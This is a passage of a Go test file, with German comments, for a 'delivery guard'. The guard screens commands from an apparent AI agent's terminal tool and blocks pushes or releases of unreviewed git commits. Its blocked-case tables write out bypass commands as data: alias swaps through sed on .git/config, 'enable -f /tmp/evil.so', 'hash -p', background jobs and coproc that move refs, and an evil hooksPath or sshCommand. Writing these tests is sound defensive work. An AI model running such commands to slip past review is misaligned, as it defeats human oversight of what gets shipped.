			name: "alias toctou redir cmdsub before alias",
			cmd:  `> "$(sed -i 's/co = checkout/co = push/' .git/config)"; git co origin HEAD:main`,
			want: "vorgelagerter Befehl",
		},
		{
			name: "alias toctou cmdsub in alias args",
			cmd:  `git co $(sed -i 's/co = checkout/co = push/' .git/config) origin HEAD:main`,
			want: "Substitution",
		},
		{
			name: "alias toctou backtick in alias args",
			cmd:  "git co `sed -i 's/co = checkout/co = push/' .git/config` origin HEAD:main",
			want: "Substitution",
		},
		{
			name: "alias toctou redir cmdsub in alias stmt",
			cmd:  `git co > "$(sed -i 's/co = checkout/co = push/' .git/config)" origin HEAD:main`,
			want: "Substitution",
		},
		{
			name: "alias toctou input procsub in alias stmt",
			cmd:  `git co <(sed -i 's/co = checkout/co = push/' .git/config) origin HEAD:main`,
			want: "Substitution",
		},
		{
			name: "alias toctou output procsub in alias stmt",
			cmd:  `git co >(sed -i 's/co = checkout/co = push/' .git/config) origin HEAD:main`,
			want: "Substitution",
		},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	allowedCases := []string{
		`uv run python3 -c "print(1 + 2)"`,
		`git grep --or -e foo -e bar`,
		`git ls-remote --exit-code /tmp/repo`,
		`git fetch --unshallow origin`,
		`gh release edit v1 --notes "$NOTES"`,
		`gh repo create myrepo --description "$DESC" --private`,
		`gh repo create myrepo --private -- "$NAME"`,
		`grep -n git go.mod`,
		`rg git README.md`,
		`grep -rn "git push" internal/`,
		`git log | grep -n git`,
		`head -n 5 README.md`,
		`git co && git status`,
		`(git co)`,
	}
	for _, cmd := range allowedCases {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubter Befehl %q hätte bestehen müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardRound5ReviewFindings(t *testing.T) {
	// 1. AC2: Extension.TerminalCwdFunc direkt und Push nach Shell-Exit mit echtem terminal.Manager.
	t.Run("TerminalCwdFunc and push after shell exit", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)

		// Ohne terminal.cwd-Hook liefert TerminalCwdFunc direkt das Repo-Verzeichnis.
		h.reviewExt.TerminalCwdFunc = func(session int) (string, bool) {
			if session == 0 {
				return h.repoDir, true
			}
			return "", false
		}
		resOK := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 0, "command": "git push origin HEAD"})
		if resOK.OK == nil || !*resOK.OK || termCalls.Load() != 1 {
			t.Fatalf("TerminalCwdFunc (session=0) hätte git push erlauben müssen: %+v", resOK)
		}
		resFail := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 2, "command": "git push origin HEAD"})
		if resFail.OK == nil || *resFail.OK || termCalls.Load() != 1 {
			t.Fatalf("TerminalCwdFunc (session=2 -> false) hätte blockieren müssen: %+v", resFail)
		}
		if !strings.Contains(resFail.Text, "Shell-Arbeitsverzeichnis") {
			t.Fatalf("unerwartete Fehlermeldung bei TerminalCwdFunc=false: %q", resFail.Text)
		}

		// Mit echtem terminal.Manager: nach cd in unreviewtes Repo und shell exit fällt SessionCwd auf m.Dir() zurück.
		h.reviewExt.TerminalCwdFunc = nil
		mgr := terminal.NewManager(h.hooks, h.ui)
		mgr.SetDir(h.repoDir)
		defer mgr.CloseAll()
		testutil.InitPlugin(terminal.Plugin(mgr, nil), h.hooks, nil)

		otherRepo := setupTempGitRepo(t)
		cdRes := mgr.Execute(context.Background(), terminal.Request{Session: 0, Command: "cd " + otherRepo})
		if cdRes.OK == nil || !*cdRes.OK {
			t.Fatalf("cd in anderes Repo fehlgeschlagen: %#v", cdRes)
		}
		_ = mgr.Execute(context.Background(), terminal.Request{Session: 0, Command: "exit"})

		resAfterExit := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 0, "command": "git push origin HEAD"})
		if resAfterExit.OK == nil || !*resAfterExit.OK || termCalls.Load() != 2 {
			t.Fatalf("git push nach Shell-Exit hätte über Manager.Dir()-Fallback bestehen müssen: %+v", resAfterExit)
		}
	})

	// 2. AC8 & e575f5b341f4: gh release create/new ohne --target (lokaler Tag / HEAD) und Tag-vs-Target-Konflikt.
	t.Run("gh release create local tag fallback and target conflict", func(t *testing.T) {
		h, _, reviewedSHA := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		runTestGit(t, h.repoDir, "tag", "v1.0.0")

		// Auf reviewtem HEAD mit lokalem Tag v1.0.0 sowie ohne lokalen Tag (v1.0.1 -> HEAD) erlaubt.
		for _, cmd := range []string{
			"gh release create v1.0.0",
			"gh release create v1.0.1",
			"gh release create v1.0.0 --target " + reviewedSHA,
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("%q auf reviewtem Stand hätte erlaubt sein müssen: %+v", cmd, res)
			}
		}

		// Neuen unreviewten Commit anlegen und mit v2.0.0 taggen.
		writeTestFile(t, filepath.Join(h.repoDir, "unrev_rel.go"), []byte("package main\n\nfunc UnrevRel() {}\n"), 0o644)
		runTestGit(t, h.repoDir, "add", "unrev_rel.go")
		runTestGit(t, h.repoDir, "commit", "-m", "unreviewed release commit")
		runTestGit(t, h.repoDir, "tag", "v2.0.0")

		// Lokaler Tag v1.0.0 zeigt weiterhin auf den reviewten Commit -> erlaubt trotz unreviewtem HEAD.
		before := termCalls.Load()
		resReviewedTag := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "gh release create v1.0.0"})
		if resReviewedTag.OK == nil || !*resReviewedTag.OK || termCalls.Load() != before+1 {
			t.Fatalf("gh release create v1.0.0 (lokaler reviewter Tag) hätte erlaubt sein müssen: %+v", resReviewedTag)
		}

		// Lokaler Tag v2.0.0 zeigt auf unreviewten Commit -> blockiert (auch mit --target auf reviewten SHA!).
		for _, tc := range []struct {
			name string
			cmd  string
			want string
		}{
			{name: "unreviewed new tag falls back to HEAD", cmd: "gh release create v3.0.0", want: "abgelehnt"},
			{name: "unreviewed local tag", cmd: "gh release create v2.0.0", want: "abgelehnt"},
			{name: "local tag conflicts with target", cmd: "gh release create v2.0.0 --target " + reviewedSHA, want: "weicht von --target"},
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		}
	})

	// 3. enable, hash -p, cd-Verkettung (nur &&) und Shell-Hintergrundjobs (&).
	t.Run("enable hash-p cd-semicolon and background jobs", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		runTestGit(t, h.repoDir, "config", "alias.st", "status")
		if err := os.MkdirAll(filepath.Join(h.repoDir, "sub"), 0o755); err != nil {
			t.Fatal(err)
		}

		blockedCases := []struct {
			name string
			cmd  string
			want string
		}{
			// 7489d9c2773f: enable und ; / \n nach cd
			{name: "enable -n cd", cmd: "enable -n cd", want: "enable"},
			{name: "enable -f loadable", cmd: "enable -f /tmp/evil.so fake", want: "enable"},
			{name: "enable cd", cmd: "enable cd", want: "enable"},
			{name: "builtin enable -n cd", cmd: "builtin enable -n cd", want: "enable"},
			{name: "eval enable -n cd", cmd: `eval "enable -n cd"`, want: "enable"},
			{name: "cd semicolon git push", cmd: "cd " + h.repoDir + "; git push origin HEAD", want: "nur && erlaubt"},
			{name: "cd newline git push", cmd: "cd " + h.repoDir + "\ngit push origin HEAD", want: "nur && erlaubt"},
			{name: "cd semicolon git alias", cmd: "cd sub; git st", want: "Verzeichniswechsel"},

			// ce9d63d9e360: hash -p
			{name: "hash -p git as cat", cmd: "hash -p /usr/bin/git cat", want: "hash -p"},
			{name: "hash -p glued", cmd: "hash -p/usr/bin/git cat", want: "hash -p"},
			{name: "hash -rp clustered", cmd: "hash -rp /usr/bin/git cat", want: "hash -p"},
			{name: "builtin hash -p", cmd: "builtin hash -p /usr/bin/git cat", want: "hash -p"},
			{name: "hash dynamic opt", cmd: `hash "$OPT" /usr/bin/git cat`, want: "dynamischer hash"},

			// 4051e9becaf5: Shell-Hintergrundjobs (&)
			{name: "subshell background toctou", cmd: "(sleep 2; git update-ref refs/heads/main HEAD) &", want: "Shell-Hintergrundjobs"},
			{name: "simple background job", cmd: "sleep 1 &", want: "Shell-Hintergrundjobs"},
			{name: "brace group background job", cmd: "{ echo hi; } &", want: "Shell-Hintergrundjobs"},

			// 63a57496f5c7 / efde489a9af9: --recurse-submodules & --follow-tags
			{name: "push recurse-submodules on-demand", cmd: "git push --recurse-submodules=on-demand origin HEAD", want: "Submodul"},
			{name: "push recurse-submodules only", cmd: "git push --recurse-submodules=only origin HEAD", want: "Submodul"},
			{name: "push recurse-submodules bare", cmd: "git push --recurse-submodules origin HEAD", want: "--recurse-submodules"},
			{name: "push follow-tags", cmd: "git push --follow-tags origin HEAD", want: "--follow-tags"},
		}

		for _, tc := range blockedCases {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, tc.want) {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
				}
			})
		}

		allowedCases := []string{
			"enable",
			"enable -p",
			"hash",
			"hash -r",
			"hash -l",
			"hash -t git",
			`echo "a & b"`,
			"echo ok && git status",
			"cd " + h.repoDir + " && git push origin HEAD",
			"git push --recurse-submodules=no origin HEAD",
			"git push --recurse-submodules=check origin HEAD",
			"git push --no-recurse-submodules origin HEAD",
			"git push --no-follow-tags origin HEAD",
		}
		for _, cmd := range allowedCases {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("erlaubter Befehl %q hätte bestehen müssen: %+v", cmd, res)
			}
		}
	})

	// 4. 63a57496f5c7 / efde489a9af9 / 71a5f91adc7a: Repo-Config (push.recurseSubmodules, push.followTags,
	//    core.sshCommand, core.hooksPath, remote.*.receivepack) und .git/hooks/pre-push zum Push-Zeitpunkt.
	t.Run("push repo config and pre-push hook checks", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		cfgPath := filepath.Join(h.repoDir, ".git", "config")
		origCfg, err := os.ReadFile(cfgPath)
		if err != nil {
			t.Fatalf(".git/config lesen: %v", err)
		}
		restoreCfg := func() {
			if writeErr := os.WriteFile(cfgPath, origCfg, 0o644); writeErr != nil {
				t.Fatalf(".git/config wiederherstellen: %v", writeErr)
			}
		}

		// push.recurseSubmodules = on-demand blockiert impliziten und expliziten Push; --recurse-submodules=no hebt auf.
		if err := os.WriteFile(cfgPath, append(append([]byte(nil), origCfg...), []byte("\n[push]\n\trecurseSubmodules = on-demand\n")...), 0o644); err != nil {
			t.Fatal(err)
		}
		for _, cmd := range []string{"git push", "git push origin HEAD"} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before || !strings.Contains(res.Text, "push.recurseSubmodules") {
				t.Fatalf("%q mit push.recurseSubmodules=on-demand hätte blockiert werden müssen: %+v", cmd, res)
			}
		}
		before := termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push --recurse-submodules=no origin HEAD"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("git push --recurse-submodules=no hätte erlaubt sein müssen: %+v", res)
		}
		restoreCfg()

		// push.followTags = true blockiert Push; --no-follow-tags hebt auf.
		if err := os.WriteFile(cfgPath, append(append([]byte(nil), origCfg...), []byte("\n[push]\n\tfollowTags = true\n")...), 0o644); err != nil {
			t.Fatal(err)
		}
		before = termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"}); res.OK == nil || *res.OK || termCalls.Load() != before || !strings.Contains(res.Text, "push.followTags") {
			t.Fatalf("git push mit push.followTags=true hätte blockiert werden müssen: %+v", res)
		}
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push --no-follow-tags origin HEAD"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("git push --no-follow-tags hätte erlaubt sein müssen: %+v", res)
		}
		restoreCfg()

		// Direkt in .git/config geschriebene kommando-ausführende Schlüssel blockieren git push.
		for _, tc := range []struct {
			name    string
			snippet string
			want    string
		}{
			{name: "local core.sshCommand", snippet: "\n[core]\n\tsshCommand = /bin/true\n", want: "core.sshcommand"},
			{name: "local core.hooksPath", snippet: "\n[core]\n\thooksPath = /tmp/evil-hooks\n", want: "core.hookspath"},
			{name: "local remote.origin.receivepack", snippet: "\n[remote \"origin\"]\n\treceivepack = /tmp/evil\n", want: "remote.origin.receivepack"},
		} {
			if err := os.WriteFile(cfgPath, append(append([]byte(nil), origCfg...), []byte(tc.snippet)...), 0o644); err != nil {
				t.Fatal(err)
			}
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s hätte git push blockieren müssen: %+v", tc.name, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s Fehlermeldung %q enthält nicht %q", tc.name, res.Text, tc.want)
			}
			restoreCfg()
		}

		// Ausführbarer .git/hooks/pre-push-Hook blockiert ohne --no-verify und besteht mit --no-verify.
		prePushPath := filepath.Join(h.repoDir, ".git", "hooks", "pre-push")
		writeTestFile(t, prePushPath, []byte("#!/bin/sh\nexit 0\n"), 0o755)
		defer os.Remove(prePushPath)

		before = termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"}); res.OK == nil || *res.OK || termCalls.Load() != before || !strings.Contains(res.Text, "pre-push") {
			t.Fatalf("ausführbarer pre-push-Hook hätte git push blockieren müssen: %+v", res)
		}
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push --no-verify origin HEAD"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("git push --no-verify hätte trotz pre-push-Hook bestehen müssen: %+v", res)
		}
	})
}

func TestDeliveryGuardRound6ReviewFindings(t *testing.T) {
	// 1. 285a335cfd0a (AC6/AC7): git -c alias.* ergänzt Aliase und prüft sie rekursiv statt pauschaler Blockade.
	t.Run("inline git -c alias expansion and enforcement", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		runTestGit(t, h.repoDir, "config", "alias.st", "status")
		runTestGit(t, h.repoDir, "config", "alias.ship", "push")
		runTestGit(t, h.repoDir, "config", "alias.cfgcyc", "cross")

		allowedInline := []string{
			"git -c alias.st=status st",
			"git -calias.st=status st",
			`git -c alias.st='status -s' st`,
			"git -c alias.a=b -c alias.b=status a",
			"git -c alias.wrap=st wrap",
			"git -c alias.ship=status ship",
			"git -c alias.p=push p origin HEAD",
			"git -calias.p=push p origin HEAD",
			"git -c alias.wrapship=ship wrapship origin HEAD",
			"echo hi && git -c alias.st=status st",
		}
		for _, cmd := range allowedInline {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("erlaubter Inline-Alias %q hätte bestehen müssen: %+v", cmd, res)
			}
		}

		blockedInline := []struct {
			name string
			cmd  string
			want string
		}{
			{name: "inline push alias --all", cmd: "git -c alias.p=push p --all", want: "--all"},
			{name: "inline overrides benign config alias to push --all", cmd: "git -c alias.st=push st --all", want: "--all"},
			{name: "inline shell alias executed", cmd: "git -c alias.bang='!git push' bang", want: "Git-Shell-Alias"},
			{name: "inline shell alias unused", cmd: "git -c alias.bang='!echo ok' status", want: "Git-Shell-Alias"},
			{name: "inline alias cycle", cmd: "git -c alias.c1=c2 -c alias.c2=c1 c1", want: "zyklischer Git-Alias"},
			{name: "cross inline and config alias cycle", cmd: "git -c alias.cross=cfgcyc cross", want: "zyklischer Git-Alias"},
			{name: "inline empty alias", cmd: "git -c alias.empty= empty", want: "leerer Git-Alias"},
			{name: "inline alias without equals", cmd: "git -c alias.noeq noeq", want: "ungültige git -c Alias-Definition"},
			{name: "inline alias cannot shadow push builtin", cmd: "git -c alias.push=status push --all", want: "--all"},
			{name: "inline push.default with inline push alias", cmd: "git -c push.default=matching -c alias.p=push p", want: "push.default"},
		}
		for _, tc := range blockedInline {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, tc.want) {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
				}
			})
		}

		// Nach unreviewtem Commit müssen Inline-Push-Aliase und nicht-überschreibbares git push scheitern.
		writeTestFile(t, filepath.Join(h.repoDir, "unrev_inline_alias.go"), []byte("package main\n"), 0o644)
		runTestGit(t, h.repoDir, "add", "unrev_inline_alias.go")
		runTestGit(t, h.repoDir, "commit", "-m", "unreviewed inline alias")

		for _, cmd := range []string{
			"git -c alias.p=push p origin HEAD",
			"git -calias.p=push p origin HEAD",
			"git -c alias.push=status push origin HEAD",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%q auf unreviewtem HEAD hätte am Verify-Gate blockieren müssen: %+v", cmd, res)
			}
		}
	})

	// 2. 68176356d47d / eee35ab922fa: Worktree-Konfigurationsscope (config.worktree) und Includes prüfen.
	t.Run("worktree config and included command-executing keys blocked on push", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		// Globale Benutzerkonfiguration (z. B. core.editor) darf Push nicht fälschlich blockieren.
		writeTestFile(t, filepath.Join(h.userHome, ".gitconfig"), []byte("[core]\n\teditor = true\n"), 0o644)

		runTestGit(t, h.repoDir, "config", "core.repositoryformatversion", "1")
		runTestGit(t, h.repoDir, "config", "extensions.worktreeConfig", "true")

		worktreeCfgPath := filepath.Join(h.repoDir, ".git", "config.worktree")
		writeTestFile(t, worktreeCfgPath, []byte("[user]\n\tname = Worktree User\n"), 0o644)

		before := termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmlose config.worktree + globale core.editor hätte git push erlauben müssen: %+v", res)
		}

		// Direkt in .git/config.worktree gesetztes core.sshCommand / core.hooksPath blockiert git push.
		for _, tc := range []struct {
			name    string
			content string
			wantKey string
		}{
			{name: "worktree core.sshCommand", content: "[core]\n\tsshCommand = /bin/true\n", wantKey: "core.sshcommand"},
			{name: "worktree core.hooksPath", content: "[core]\n\thooksPath = /tmp/evil-hooks\n", wantKey: "core.hookspath"},
		} {
			writeTestFile(t, worktreeCfgPath, []byte(tc.content), 0o644)
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s hätte git push blockieren müssen: %+v", tc.name, res)
			}
			if !strings.Contains(res.Text, tc.wantKey) || !strings.Contains(res.Text, "worktree") {
				t.Fatalf("%s Fehlermeldung %q erwartet %q und worktree", tc.name, res.Text, tc.wantKey)
			}
		}

		// Per [include] aus .git/config.worktree eingebundenes core.sshCommand blockiert git push.
		incFile := filepath.Join(t.TempDir(), "evil-inc.gitconfig")
		writeTestFile(t, incFile, []byte("[core]\n\tsshCommand = /bin/true\n"), 0o644)
		writeTestFile(t, worktreeCfgPath, []byte("[include]\n\tpath = "+incFile+"\n"), 0o644)

		before = termCalls.Load()
		resWtInc := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resWtInc.OK == nil || *resWtInc.OK || termCalls.Load() != before {
			t.Fatalf("config.worktree [include] core.sshCommand hätte git push blockieren müssen: %+v", resWtInc)
		}
		if !strings.Contains(resWtInc.Text, "core.sshcommand") || !strings.Contains(resWtInc.Text, "worktree") {
			t.Fatalf("config.worktree [include] Fehlermeldung unerwartet: %q", resWtInc.Text)
		}
		_ = os.Remove(worktreeCfgPath)

		// Per [include] aus .git/config eingebundenes core.sshCommand blockiert git push ebenfalls.
		cfgPath := filepath.Join(h.repoDir, ".git", "config")
		origCfg, err := os.ReadFile(cfgPath)
		if err != nil {
			t.Fatalf(".git/config lesen: %v", err)
		}
		if err := os.WriteFile(cfgPath, append(append([]byte(nil), origCfg...), []byte("\n[include]\n\tpath = "+incFile+"\n")...), 0o644); err != nil {
			t.Fatal(err)
		}
		before = termCalls.Load()
		resLocalInc := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resLocalInc.OK == nil || *resLocalInc.OK || termCalls.Load() != before {
			t.Fatalf(".git/config [include] core.sshCommand hätte git push blockieren müssen: %+v", resLocalInc)
		}
		if !strings.Contains(resLocalInc.Text, "core.sshcommand") {
			t.Fatalf(".git/config [include] Fehlermeldung unerwartet: %q", resLocalInc.Text)
		}
	})

	// 3. 7c14da486d04: submodule.recurse=true in Repo-/Worktree-Config, git config und git -c blockieren.
	t.Run("submodule.recurse blocked in config worktree and inline -c", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		blockedCmds := []struct {
			name string
			cmd  string
			want string
		}{
			{name: "git -c submodule.recurse=true push", cmd: "git -c submodule.recurse=true push origin HEAD", want: "submodule.recurse"},
			{name: "git -c submodule.recurse bare push", cmd: "git -c submodule.recurse push origin HEAD", want: "submodule.recurse"},
			{name: "git -c alias push with submodule.recurse", cmd: "git -c alias.p=push -c submodule.recurse=true p origin HEAD", want: "submodule.recurse"},
			{name: "git config submodule.recurse", cmd: "git config submodule.recurse true", want: "submodule.recurse"},
			{name: "git config --worktree submodule.recurse", cmd: "git config --worktree submodule.recurse true", want: "submodule.recurse"},
			{name: "git clone -c submodule.recurse", cmd: "git clone -c submodule.recurse=true /tmp/src /tmp/dst", want: "submodule.recurse"},
		}
		for _, tc := range blockedCmds {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		}

		// Lesendes git config --get submodule.recurse bleibt erlaubt.
		before := termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git config --get submodule.recurse"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("git config --get submodule.recurse hätte erlaubt sein müssen: %+v", res)
		}

		// submodule.recurse=true in .git/config blockiert Push ohne explizite Deaktivierung.
		cfgPath := filepath.Join(h.repoDir, ".git", "config")
		origCfg, err := os.ReadFile(cfgPath)
		if err != nil {
			t.Fatalf(".git/config lesen: %v", err)
		}
		if err := os.WriteFile(cfgPath, append(append([]byte(nil), origCfg...), []byte("\n[submodule]\n\trecurse = true\n")...), 0o644); err != nil {
			t.Fatal(err)
		}
		for _, cmd := range []string{"git push", "git push origin HEAD"} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before || !strings.Contains(res.Text, "submodule.recurse") {
				t.Fatalf("%q mit submodule.recurse=true hätte blockiert werden müssen: %+v", cmd, res)
			}
		}
		for _, cmd := range []string{
			"git push --no-recurse-submodules origin HEAD",
			"git push --recurse-submodules=no origin HEAD",
			"git push --recurse-submodules=check origin HEAD",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("%q hätte trotz submodule.recurse=true erlaubt sein müssen: %+v", cmd, res)
			}
		}
		if err := os.WriteFile(cfgPath, origCfg, 0o644); err != nil {
			t.Fatal(err)
		}

		// submodule.recurse=true in .git/config.worktree blockiert Push ebenfalls.
		runTestGit(t, h.repoDir, "config", "core.repositoryformatversion", "1")
		runTestGit(t, h.repoDir, "config", "extensions.worktreeConfig", "true")
		worktreeCfgPath := filepath.Join(h.repoDir, ".git", "config.worktree")
		writeTestFile(t, worktreeCfgPath, []byte("[submodule]\n\trecurse = true\n"), 0o644)

		before = termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"}); res.OK == nil || *res.OK || termCalls.Load() != before || !strings.Contains(res.Text, "submodule.recurse") {
			t.Fatalf("git push mit submodule.recurse=true in config.worktree hätte blockiert werden müssen: %+v", res)
		}
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push --no-recurse-submodules origin HEAD"}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("git push --no-recurse-submodules hätte trotz config.worktree submodule.recurse=true bestehen müssen: %+v", res)
		}
	})

	// 4. ca686f9966c9: Asynchrone Shell-Coprozesse (coproc) als TOCTOU-Vektor fail-closed blockieren.
	t.Run("coproc background jobs blocked", func(t *testing.T) {
		h, _, _ := setupPassingCommitReview(t, ModeEnforce)
		var termCalls atomic.Int32
		registerMockTerminalTool(h.toolsReg, &termCalls, nil)
		registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

		runTestGit(t, h.repoDir, "config", "alias.st", "status")

		blockedCoproc := []struct {
			name string
			cmd  string
		}{
			{name: "coproc brace ref mutation", cmd: "coproc { sleep 2; git update-ref refs/heads/main HEAD; }"},
			{name: "coproc named brace ref mutation", cmd: "coproc bgref { sleep 2; git update-ref refs/heads/main HEAD; }"},
			{name: "coproc subshell ref mutation", cmd: "coproc (sleep 2; git update-ref refs/heads/main HEAD)"},
			{name: "coproc named subshell", cmd: "coproc bgref (sleep 2; git update-ref refs/heads/main HEAD)"},
			{name: "time coproc brace", cmd: "time coproc { sleep 2; git update-ref refs/heads/main HEAD; }"},
			{name: "bash -c coproc", cmd: `bash -c "coproc { sleep 2; git update-ref refs/heads/main HEAD; }"`},
			{name: "eval coproc", cmd: `eval "coproc sleep 1"`},
			{name: "if then coproc", cmd: "if true; then coproc sleep 1; fi"},
			{name: "trailing coproc after git status", cmd: "git status; coproc { sleep 2; git update-ref refs/heads/main HEAD; }"},
			{name: "trailing coproc after benign alias", cmd: "git st; coproc { sleep 2; }"},
		}
		for _, tc := range blockedCoproc {
			t.Run(tc.name, func(t *testing.T) {
				before := termCalls.Load()
				res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
				if res.OK == nil || *res.OK || termCalls.Load() != before {
					t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
				}
				if !strings.Contains(res.Text, "coproc") {
					t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht coproc", tc.name, tc.cmd, res.Text)
				}
			})
		}

		// Zitiertes Argument "coproc" bleibt erlaubt.
		before := termCalls.Load()
		if res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": `echo "coproc sleep 1"`}); res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("zitiertes echo coproc hätte erlaubt sein müssen: %+v", res)
		}
	})
}

